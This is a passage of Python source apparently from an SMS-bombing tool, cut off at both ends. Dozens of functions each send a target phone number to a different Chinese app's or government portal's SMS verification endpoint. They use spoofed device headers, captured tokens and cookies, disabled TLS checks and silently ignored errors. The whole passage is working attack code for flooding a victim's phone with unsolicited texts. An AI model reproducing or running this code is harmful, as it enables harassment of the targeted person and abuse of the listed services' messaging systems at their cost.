    v14 = {'phone': phone, 'sType': '1', 'netType': '99427538', 'vp': '7CE9F23021E07E7E6AEFF0739774D337'}
    try:
        requests.get(v11, params=v14, timeout=15, verify=False)
    except:
        pass

def send_036(phone):
    v11 = 'https://m.epiaom.com/project2/web/'
    v14 = {'r': '/portal/User-getVcode'}
    v15 = {'type': 'sms', 'phone': phone, 'on': 'login'}
    v12 = {'User-Agent': 'okhttp/3.10.0', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        requests.post(v11, params=v14, data=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_037(phone):
    v11 = 'https://api-cn01.tange365.com/app/user/captcha/send'
    v13 = {'X-Tg-App-Sdk-Version': '22098', 'X-Tg-Sdk-Version': '22098', 'app_version_no': '31489', 'appid': '5920020', 'appstore': 'default', 'area_code': '86', 'country_code': 'CN', 'language': 'zh-cn', 'pkgname': 'com.tange365.icam365', 'platform': 'android', 'scene': 'REGISTER', 'username': phone, 'version': '3.61.4', 'version_no': '31489'}
    v12 = {'User-Agent': 'okhttp/4.10.0', 'Accept-Encoding': 'gzip', 'content-type': 'application/json; charset=UTF-8'}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_038(phone):
    v11 = 'https://bds-api-cn.baseus.cn/app/account/sendSms'
    v15 = {'mobile': phone, 'type': '2'}
    v12 = {'User-Agent': 'okhttp/4.11.0', 'Accept-Encoding': 'gzip', 'platform': '1', 'auth': '', 'osversion': '16', 'brand': 'OnePlus', 'model': 'PJE110', 'lang': 'zh_CN', 'appversion': '2.13.1', 'versioncode': '172', 'channel': 'oppo', 'env': 'CN', 'cache-control': 'no-cache'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_039(phone):
    v11 = 'https://api-game.duodian.cn/api/account/sendVCode'
    v15 = {'phone': phone, 'type': '0'}
    v12 = {'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36', 'Accept-Encoding': 'gzip', 'token': 'mO6wMb6+aAoXqM6EP7XuzWlCl/9Bb2L6TyNPaFul8oLyooEM11nl/YO0P2GtE9d/0cc/9yjyF18mc7pncw9dQA==', 'deviceid': '9f6748d0a1f1456cbbf0f3ff4c0a7c0f', 'devicetoken': '1D3B4F41B58F48B276D7B66211680A0EA75CEBC3', 'x-versioncode': '3.3.4', 'x-versionnumber': '349', 'screenwidth': '1080', 'x-channel': 'freeoppo', 'devicebrand': 'OnePlus', 'androidid': '5dc50c268766b0b6', 'packagename': 'com.duodian.freehire', 'model': 'PJE110', 'systemversion': '16', 'mainversion': '3.0.6', 'lebianversioncode': '1780398491', 'source': 'android', 'x-apptype': '0', 'buildpacktime': '2026-06-02 19:08:11', 'vendorsystemversion': 'unknown'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_062(phone):
    v11 = 'https://jzmerchant-passportweb.daojia.com/mobile/getcode'
    v14 = {'uid': '', 'bu': '1011', 'mobile': phone, 'newVersion': '1'}
    v12 = {'User-Agent': 'okhttp/4.8.0', 'Accept-Encoding': 'gzip', 'imei-en': 'B18C3951EFDECEE24D3CBA5B037198642636CB1F7909E26C4D0DBC90288633E6E42202E76DC04D96F0EF77E94314F634', 'appversion': '9.4.40', 'c': '111aa95eae00bc5000314ad35586efe0', 'appbrand': 'OnePlus', 'os': 'android', 'i': '2', 'pmodel': 'PJE110', 'logintype': 'PassportLogin', 'appid': '30', 'from': 'ayi', 'androidosversion': '16', 'gpscityid': '2346', 'serviceid': '101', 'channelid': 'ayi_oppo', 'content-length': '0', 'Cookie': 'djfrtappversion=9.4.40;dj_imei_en=B18C3951EFDECEE24D3CBA5B037198642636CB1F7909E26C4D0DBC90288633E6E42202E76DC04D96F0EF77E94314F634;djbusiness=101;djclient=30;djcpassimei=ffffffff94e8f6f5ffffffffa1a4674b;dj_os=android;dj_mac=;djfrtimei_en=B18C3951EFDECEE24D3CBA5B037198642636CB1F7909E26C4D0DBC90288633E6E42202E76DC04D96F0EF77E94314F634;djfrtappid=58daojiaapp-ayi-android;djfrtimei=ffffffff94e8f6f5ffffffffa1a4674b;djcpassappid=jiazheng-android;dj_imei=ffffffff94e8f6f5ffffffffa1a4674b;djcpassimei_en=;; djfrtappversion=9.4.40; dj_imei_en=B18C3951EFDECEE24D3CBA5B037198642636CB1F7909E26C4D0DBC90288633E6E42202E76DC04D96F0EF77E94314F634; djbusiness=101; djclient=30; djcpassimei=ffffffff94e8f6f5ffffffffa1a4674b; dj_os=android; dj_mac=; djfrtimei_en=B18C3951EFDECEE24D3CBA5B037198642636CB1F7909E26C4D0DBC90288633E6E42202E76DC04D96F0EF77E94314F634; djfrtappid=58daojiaapp-ayi-android; djfrtimei=ffffffff94e8f6f5ffffffffa1a4674b; djcpassappid=jiazheng-android; dj_imei=ffffffff94e8f6f5ffffffffa1a4674b; djcpassimei_en='}
    try:
        requests.post(v11, params=v14, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_041(phone):
    v11 = 'https://jdapi.jd121.cn/uc/v2/getSMSCode'
    v14 = {'account': phone, 'sign_type': '1', 'use_type': '1'}
    v12 = {'User-Agent': 'okhttp/4.9.0', 'Accept-Encoding': 'gzip', 'sourcetype': '1025', 'sdkint': '36', 'os': 'android', 'brand': 'OnePlus', 'model': 'PJE110', 'channeltype': 'oppo100_307_1025', 'versioncode': '84', 'versionname': 'v1.8.3', 'osversion': '16', 'username': ''}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_042(phone):
    v11 = 'https://www.budingscan.com/server/send_msg'
    v15 = {'current_device': 'A-20a775079b7f9319da11ee72b56d1304b', 'phone': phone, 'nationCode': '86'}
    v12 = {'User-Agent': 'okhttp/4.9.2', 'Accept': 'application/json;UTF-8', 'Accept-Encoding': 'gzip', 'X-AI-GATEWAY-APP-ID': '0717955433', 'X-AI-GATEWAY-TIMESTAMP': str(int(time.time())), 'X-AI-GATEWAY-NONCE': 'rcs4uqb70JDDl8Ga', 'X-AI-GATEWAY-SIGNED-HEADERS': 'x-ai-gateway-app-id;x-ai-gateway-timestamp;x-ai-gateway-nonce', 'X-AI-GATEWAY-SIGNATURE': '7Za843tmFVIhcrluKdwwaSTt9OKVxI/ALplxQBUOofc=', 'X-request-id': 'f8dd9d8d-5e2e-4cd9-8d46-38219c247d43', 'X-device-id': 'e088a208-68a9-11f1-b6b6-b49691e04e00', 'X-phone-id': 'A-20a775079b7f9319da11ee72b56d1304b', 'X-uid': '', 'Accept-Language': 'zh-CN', 'X-nation': 'China', 'X-phone-os': 'android', 'X-ver': '3.6.3.0_public', 'X-phone-name': 'PJE110', 'X-brand': 'OnePlus', 'X-package-name': 'com.wibo.bigbang.ocr', 'X-channel': 'oppo'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_043(phone):
    try:
        v11 = 'https://ydcsmini.yundasys.com/gateway/interface'
        v27 = str(int(time.time() * 1000))
        v15 = {'appid': 'wsrkg5oi7wuxe7sk', 'version': 'V1.0', 'req_time': int(v27), 'action': 'miniProgramService.miniProgramService.user.sendSms', 'option': False, 'data': {'phone': phone}}
        v12 = {'Host': 'ydcsmini.yundasys.com', 'Connection': 'keep-alive', 'charset': 'utf-8', 'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36', 'content-type': 'application/json', 'Accept-Encoding': 'gzip,compress,br,deflate', 'Referer': 'https://servicewechat.com/wx5e4e67fa47cfe658/351/page-frame.html'}
        requests.post(v11, headers=v12, json=v15, timeout=10, verify=False)
    except:
        pass

def send_044(phone):
    v11 = 'https://service-account.qiuxiang.tech/api/sms/bao'
    v14 = {'phone': phone}
    v12 = {'Authorization': '', 'App-Ver': '1.1.51.8', 'DeviceId': '97593b844370ce7adf3985123c81b89c122629a7e443ff70700866f66279391d', 'Os-Platform': 'android', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Host': 'service-account.qiuxiang.tech', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'acw_tc=7030ae0b17818582157593157ef90b97424259e6d2cc6bf8323f0acc0b; cdn_sec_tc=7030ae0b17818582157593157ef90b97424259e6d2cc6bf8323f0acc0b'}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_045(phone):
    v11 = 'https://www.cdrtc.cn/anvrnumapi/vrnumbera/auth/sendAuthCode'
    v15 = {'mobile': phone, 'type': 'bind'}
    v12 = {'Accept-Language': 'zh-CN,zh;q=0.8', 'User-Agent': 'okhttp-okgo/jeasonlzy', 'apiInfo': '{"brand":"vivo","buildVersion":"5","channel":"4","model":"iPA2375","osInfo":"Jovi OSDPD2221_A_14.1.7.31.W10.V000L1","phone":"","plat":"android","version":"1.1.2","userId":346421,"platformCode":"android"}', 'Authorization': 'Bearer eyJraWQiOiIzNDY0MjFfMSIsInR5cCI6IkpXVCIsImFsZyI6IkhTMjU2In0.eyJpc3MiOiJ4eHh4eHgiLCJleHAiOjM5Mjk0NDUxNTB9.fnm-zQYDptTtnD0Y_sU29H-xaEgR-9DLPaqYUanWNa8', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'www.cdrtc.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_046(phone):
    v11 = 'http://101.42.133.143:6001/api/datacenter/sms/getVerificationCode'
    v14 = {'phoneOn': phone}
    v12 = {'channel': '3', 'deviceId': 'e14e30ccfddeee01', 'packageName': 'com.xhhz.sxmcthm', 'oaid': '97593b844370ce7adf3985123c81b89c122629a7e443ff70700866f66279391d', 'deviceType': 'VIVO', 'osVersion': 'iPA2375', 'androidVersionCode': '2', 'androidSysVersion': '14', 'networkType': 'WIFI', 'accessType': '0', 'isSimCard': '1', 'vpn': '1', 'matchPackage': '0', 'Content-Type': 'application/json', 'Content-Length': '0', 'Host': '101.42.133.143:6001', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.9.1'}
    try:
        requests.post(v11, params=v14, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_064(phone):
    v11 = 'https://iot-app.supor.com/iot/app/v1/user/sendSmsCode'
    v13 = {'areaCode': '+86', 'mobile': phone}
    v12 = {'token-header': 'Authorization', 'Authorization': 'Bearer', 'uniqueId': 'ANDROID-00000000-79b3-90c2-0000-000079b390c2', 'appVersion': '3.6.2', 'source': 'ANDROID', 'lat': '', 'lon': '', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'iot-app.supor.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.14.9'}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_048(phone):
    v11 = 'https://qingjava.qingchunshidai.com/wsapi/noLogin/sendLoginCodeMsg'
    v14 = {'phone': phone}
    v12 = {'X-Platform': 'uni-app', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Content-Length': '0', 'Host': 'qingjava.qingchunshidai.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        requests.post(v11, params=v14, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_049(phone):
    v11 = 'https://portal.fluga.com/AppPortal/getSmsValidCode'
    v14 = {'osType': 'android', 'version': '3.4.0', 'lang': 'zh'}
    v15 = {'areaId': '1', 'mobile': phone, 'type': '3'}
    v12 = {'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'portal.fluga.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.9.1'}
    try:
        requests.post(v11, params=v14, data=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_050(phone):
    v11 = 'https://app.kaishisong.com/send_sms_code'
    v15 = {'type': '1', 'tel': phone, 'client_type': '2', 'sms_secret': '6f7010c4005cd91e2ba7f237644e7f2e'}
    v12 = {'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'app.kaishisong.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.12'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_051(phone):
    v11 = 'https://api.sxweiyong.com/qmd/sms'
    v14 = {'phone': phone}
    v12 = {'Authorization': '', 'deviceType': 'android', 'device': 'DEVICE:vivo, MODEL: iPA2375, SDK: 34, VERSION.RELEASE: 14, DISPLAY: DPD2221_A_14.1.7.31.W10.V000L1, FINGERPRINT: vivo/DPD2307/DPD2307:14/UP1A.231005.007/compiler03131033:user/release-keys, ID: UP1A.231005.007', 'version': '1.6.2', 'Host': 'api.sxweiyong.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.13'}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_052(phone):
    v11 = 'https://api.app.vqiot.com/login/sendVerificationCode'
    v19 = str(int(time.time() * 1000))
    v20 = ''.join(random.choices(string.ascii_letters + string.digits, k=6))
    v14 = {'mobile': phone}
    v12 = {'token': '', 'appId': 'sdbj6a8xhgwm', 'sign': '1fb04c0626cdae949c47a6f018366f3f', 'timestamp': v19, 'nonce': v20, 'appPackageName': 'com.dqme.youge', 'version': 'v3.0', 'grayversion': '283722700600378019', 'Content-Length': '0', 'Host': 'api.app.vqiot.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.14.9'}
    try:
        requests.post(v11, params=v14, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_053(phone):
    v11 = f'https://zyj.gzjingzhen.com/api/v2/sms/send?phone={phone}'
    v12 = {'Authorization': '', 'Accept': 'application/json, text/plain, */*', 'distributorId': '2713', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json;c=utf-8;', 'Host': 'zyj.gzjingzhen.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        requests.post(v11, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_054(phone):
    v11 = 'https://api.yangshif.com/v1/app/SendSmsCode'
    v12 = {'X-Access-Token': '', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'api.yangshif.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.12.0'}
    v15 = {'mobile': phone}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_055(phone):
    v11 = 'https://guard.duoqin.com/app/code'
    v14 = {'phone': phone}
    v12 = {'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36 uni-app Html5Plus/1.0 (Immersed/40.0)', 'Connection': 'Keep-Alive', 'Accept': 'application/json, text/plain, */*', 'Accept-Encoding': 'gzip'}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_056(phone):
    v11 = 'https://app.3985.site/stu-mob-mon-customer/api/v1/members/sendVCode'
    v13 = {'phone': phone, 'channel': 'parent_oppo', 'versionCode': '62'}
    v12 = {'User-Agent': 'okhttp/4.9.1', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json; charset=utf-8'}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_057(phone):
    v11 = 'https://api-game.zubajiezuhao.com/api/account/sendVCode'
    v13 = {'phone': phone, 'type': '0'}
    v12 = {'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36', 'Accept-Encoding': 'gzip', 'token': 'F+nFFZSjs28m7/JrEEH3nd+h49LUaCMV8WjMvVZKiWn02all8xZjUWkr+5iriqs/HrK7LtQTSIKziJFJeH6ftw==', 'deviceid': 'adfc6f1f9b4d4e7495822b74e1ae3d60', 'devicetoken': '7FCD6CE440D68B6FFA9C7FDB515C919972C3545C', 'x-versioncode': '1.0.5', 'x-versionnumber': '105', 'screenwidth': '1080', 'x-channel': 'zuhaohuoppo', 'devicebrand': 'OnePlus', 'androidid': '30df061e4147d019', 'packagename': 'com.ddxf.c.zhhu', 'model': 'PJE110', 'lebianversioncode': '105', 'systemversion': '16', 'vendorsystemversion': 'unknown'}
    try:
        requests.post(v11, data=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_058(phone):
    v11 = 'http://community.blackview4g.com/community/api/verification-code/sms'
    v14 = {'': '', 'phone': phone}
    v12 = {'User-Agent': 'okhttp/3.14.9', 'Connection': 'close', 'Accept-Encoding': 'gzip', 'App-Key': 'LingduCarLife', 'webp': 'true', 'Content-Length': '0'}
    try:
        requests.post(v11, params=v14, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_059(phone):
    v11 = 'https://api.niuche56.com/driver/get_sms'
    v14 = {'username': phone, 'type': 'type'}
    v12 = {'User-Agent': 'okhttp/5.0.0-alpha.7', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'accessToken': '', 'deviceId': 'aeb1a9d9119a79e31c1f1224def54e1d', 'appVersion': 'Android 2.4.63', 'model': 'PJE110', 'cpu': '["arm64-v8a","armeabi-v7a","armeabi"]', 'sdk': '36', 'androidVersion': '16', 'brand': 'OnePlus', 'serial': 'unknown'}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_060(phone):
    v11 = 'https://mallapipreview.qibingdaojia.com/smsSendService/sendSmsCaptcha'
    v14 = {'phoneNumber': phone}
    v13 = {'templateCode': 'SMS_200181176', 'signName': '奇兵到家'}
    v12 = {'User-Agent': 'Android;PJE110_16.0.3.500(CN01);OnePlus;PJE110;1080*2208;version:8.64.0', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json;charset=utf-8', 'X-CLIENT-ID': 'Android_SJ', 'X-TIMESTAMP': '1781951230534', 'X-APP-VERSION': '8.64.0'}
    try:
        requests.post(v11, params=v14, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_061(phone):
    v11 = 'https://job.sdjuliangnet.com/lanrenapi.php/index/sendsmsv2'
    v13 = {'api_city': '', 'api_device_id': '638335776674244', 'channel': '10', 'tel': phone, 'type': '1', 'app_id': '2', 'sub_channel': '', 'api_version_code': '120', 'api_dev': 'F1B4E3F9825A4A4DB468EBF1CA0FD6C38d167affd63c32abfa58766cb5017157'}
    v12 = {'User-Agent': 'okhttp/5.0.0-alpha.2', 'Accept-Encoding': 'gzip'}
    try:
        requests.post(v11, data=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_062(phone):
    v11 = 'https://user.daojia.com/mobile/getcode'
    v14 = {'cityid': '1'}
    v13 = {'uid': '', 'bu': '101', 'mobile': phone, 'newVersion': '1'}
    v12 = {'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 16; PJE110 Build/TP1A.220905.001) jiazheng/android/9.4.10.0', 'Accept-Encoding': 'gzip', 'imei-en': 'B18C3951EFDECEE24D3CBA5B0371986417202C29D28E8294916A6DE80240E2EB2FAA02158B159002EAFC7E2BD144625E', 'c': 'c4334241404613668294f66c04b5c00f', 'mobile-board': 'PJE110', 'mobile': '', 'modle': '', 'i': '1', 'd-version': '9.4.10.0', 'cityid': '1', 'version': '9.4.10.0', 'uidmi': '', 'nonce': '19706709-29b2-4e96-9813-33dbebe88e55', 'token': '', 'uid': '', 'caller': 'djandroid', 'imei-real-en': '', 'appid': '22', 'd-appid': '101', 'channelid': 'oppo', 'mobile-version': '16', 'timestamp': '1781951904261', 'Cookie': 'djfrtappversion=9.4.10.0;dj_imei_en=B18C3951EFDECEE24D3CBA5B0371986417202C29D28E8294916A6DE80240E2EB2FAA02158B159002EAFC7E2BD144625E;dj_log_uuid=fd94e554f70a49b1a74e202e9efdc21a;dj_cityid=1;djclient=22;dj_scwidth=1080;dj_os=android;dj_location_detail=%E4%BA%94%E9%81%93%E5%8F%A3;djfrtimei_en=B18C3951EFDECEE24D3CBA5B0371986417202C29D28E8294916A6DE80240E2EB2FAA02158B159002EAFC7E2BD144625E;djfrtappid=58daojiaapp-jiazheng-android;dj_scheight=2208;dj_addr_id=%E6%B5%B7%E6%B7%80%E5%8C%BA;dj_usergroup=1;dj_bideviceid_en=;app_location=0,0;dj_appversion=9.4.10.0;dj_current_cityid=;djbusiness=101;isNewUser=0;app_usergroup=1;dj_current_location_detail=;dj_current_cityname=;dj_appid=22;dj_appchannel=oppo;dj_current_location=%2C;djfrtimei=ffffffff94e8f6f5000000001a248dd9;dj_cityname=%E5%8C%97%E4%BA%AC;dj_appname=58daojiaapp-jiazheng-android;dj_location=116.3367130000%2C39.9930060000;'}
    try:
        requests.post(v11, params=v14, data=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_063(phone):
    v11 = 'https://prd-xlcd.guoheng.com.cn/cdt-charge/auth/sms/code'
    v14 = {'unionId': ''}
    v13 = {'phone': phone, 'type': 1, 'validate': ''}
    v12 = {'User-Agent': 'okhttp/4.2.2', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'traceId': '17822692401450200760615400000000000000000000000000000000', 'Authorization': '', 'ip': '192.168.10.113', 'FrontType': 'egc-mobile-ui', 'terminalType': 'android', 'terminalVersion': '2.12.12', 'phoneType': 'PJE110', 'osVersion': '16', 'channel': 'cdt', 'deviceNo': 'baf4076bad378b720f8313f3306c5132', 'Content-Type': 'application/json; charset=UTF-8', 'Cache-Control': 'no-cache'}
    try:
        requests.post(v11, params=v14, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_064(phone):
    v11 = 'https://iot-app.supor.com/iot/app/v1/user/sendSmsCode'
    v13 = {'areaCode': '+86', 'mobile': phone}
    v12 = {'User-Agent': 'okhttp/3.14.9', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'token-header': 'Authorization', 'Authorization': 'Bearer', 'uniqueId': 'ANDROID-ffffffff-ab86-9c00-ffff-ffffab869c00', 'appVersion': '3.6.2', 'source': 'ANDROID', 'lat': '', 'lon': '', 'Content-Type': 'application/json; charset=UTF-8'}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_065(phone):
    v11 = 'https://appapi.lvcchong.com/appBaseApi/codeVerifySendRegisterSms'
    v14 = {'channelMessage': 'LVCC-A-PH_2.8.1_OPPO-A6'}
    v13 = {'mobile': phone, 'ownerId': '0'}
    v12 = {'User-Agent': 'okhttp/4.9.3', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'token': '', 'device_type': 'PJE110', 'device_id': '', 'device_mac': '', 'device_os': 'Android16', 'device_name': 'kalama', 'device_os_version': '16', 'app_version': '2.8.1', 'channel_name': 'prodOppo'}
    try:
        requests.post(v11, params=v14, data=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_066(phone):
    v11 = 'https://cxjapp.chexiang.com/service/app/user/getSmsCode'
    v13 = {'accountName': phone, 'useType': 3, 'appCode': 'MongoToC', 'accountType': '2'}
    v12 = {'User-Agent': '{"appCode":"MongoToC","appVersion":"9.1.6","clientId":"188957061e2847379d63f33c87b77bd5","deviceId":"ffffffff-eedc-d96b-0000-00005d7efd3d","deviceManufacturer":"OnePlus","origin":"Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36","plateformType":"android","signVersion":"0.2","signature":"","sourceCode":"CXB0017","userToken":""}', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Content-Type': 'application/json', 'sec-ch-ua-platform': '"Android"', 'saikemobilehead': '{"deviceId":"ffffffff-eedc-d96b-0000-00005d7efd3d","appVersion":"9.1.6","plateformType":"android","clientId":"188957061e2847379d63f33c87b77bd5","sourceCode":"CXB0017","appCode":"MongoToC","deviceManufacturer":"OnePlus","userToken":""}', 'sec-ch-ua': '"Not)A;Brand";v="8", "Chromium";v="138", "Android WebView";v="138"', 'sec-ch-ua-mobile': '?1', 'Origin': 'https://cxjapp.chexiang.com', 'X-Requested-With': 'com.saike.android.mongo', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://cxjapp.chexiang.com/cx/cxj/web/pages/login/mslogin?backUrl=%2Fpages%2Fmember%2Findex', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7', 'Cookie': 'user_trace_cookie=CiA9E2o7YyOSRBPRxl7rAg==; sl-session=9dfiH6O0PGrTanV2ZAXw/Q==; scookie0=4f50b52591354591bd44352885316c05; scookie1=1782276900498; cxjapp_platform_data=%7B%22uuid%22%3A%224AC7A652-6614-4D0E-94A6-2430B3BBD580%22%2C%22version%22%3A%22H5_6.7.5%22%2C%22cityName%22%3A%22%u4E0A%u6D77%u5E02%22%2C%22cityCode%22%3A%22310100%22%2C%22userId%22%3A%22%22%2C%22mobile%22%3A%22%22%7D; scookie2=1782276900938'}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_067(phone):
    v11 = 'https://12345.linyi.gov.cn/gov/app-auth/member/phonecode'
    v14 = {'e': '1'}
    v13 = {'phone': phone}
    v12 = {'User-Agent': 'null chuangqi.o.409.cn.gov.linyi12345/1.1.83', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'version': '1.1.83', 'orgid': '409', 'platform': 'android', 'imei': '', 'CQ-AGENT': '{"os":"android","imei":"028cb2191e6019a1","osversion":"16","network":"wifi","version":"1.1.83","core":"2.2.1"}', 'cq-token': '', 'Content-Type': 'application/json; charset=UTF-8', 'Cookie': 'orgid=409; redirectToken=79a64988c55140e1b58d12d5591200fa-177253471; redirect='}
    try:
        requests.post(v11, params=v14, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_068(phone):
    v11 = 'https://customer.yueyequan.cn/comu-mem/v1/account/sec/account/phoneReg/sendSms'
    v13 = {'mobile': phone, 'nation': '86', 'nationcode': '86', 'phone': phone}
    v12 = {'User-Agent': 'okhttp/4.2.0 (Android 16; OnePlus PJE110 Build/U.33c6f5d-1187a86-1187a84 4.1.4 41040 release baic-orv-app-android baicorvApp baic-orv-app-android)', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'identity', 'br_interactive_uuid': '2999d972-e102-4bfd-bc25-e92d563cf1d6', 'buildVersion': '41040', 'appInfo': '{"appVersion":"4.1.4","osVersion":"Android 16","appType":"Android","deviceId":"1527bc0be8bc47a8c59cd95ecee2a8cc@1782048905999","deviceName":"OnePlus PJE110"}', 'appTheme': 'AQUA', 'Cache-Control': 'no-cache', 'userid': '', 'ice-auth-appkey': '78508a5a04494c3baf1667a5a9b82acd', 'ice-auth-sign': 'b9c04b9e3cb989cd460f4f77e28039d187c69b7a293d29d4b9bbad0fdb93a3f70a3b06d4dee5c0c9abbd6483aafeebcb', 'ice-auth-timestamp': '1782384198661', 'Content-Type': 'application/json;charset=UTF-8', 'Cookie': ';;;;'}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_069(phone):
    v11 = 'https://xyl.xinyunla.com/prod-api/api/v1/sendCode'
    v12 = {'Content-Type': 'application/json; charset=utf-8', 'Host': 'xyl.xinyunla.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.10.0'}
    v15 = {'phone': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_070(phone):
    v11 = 'https://app.xjylbz.cn/hsa-pss-appservice/app/forward/acct/appSendRegSms'
    v12 = {'Content-Type': 'application/json'}
    v15 = {'mobile': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_071(phone):
    v11 = 'https://as.hypergryph.com/general/v1/send_phone_code'
    v12 = {'Content-Type': 'application/json'}
    v15 = {'phone': phone, 'type': 2}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_072(phone):
    v11 = 'https://starrypro.lastsurvivor.cn/starry/fetchVerifyCode'
    v12 = {'Content-Type': 'application/x-www-form-urlencoded'}
    v15 = {'data': json.dumps({'mobile': phone})}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=10, verify=False)
    except:
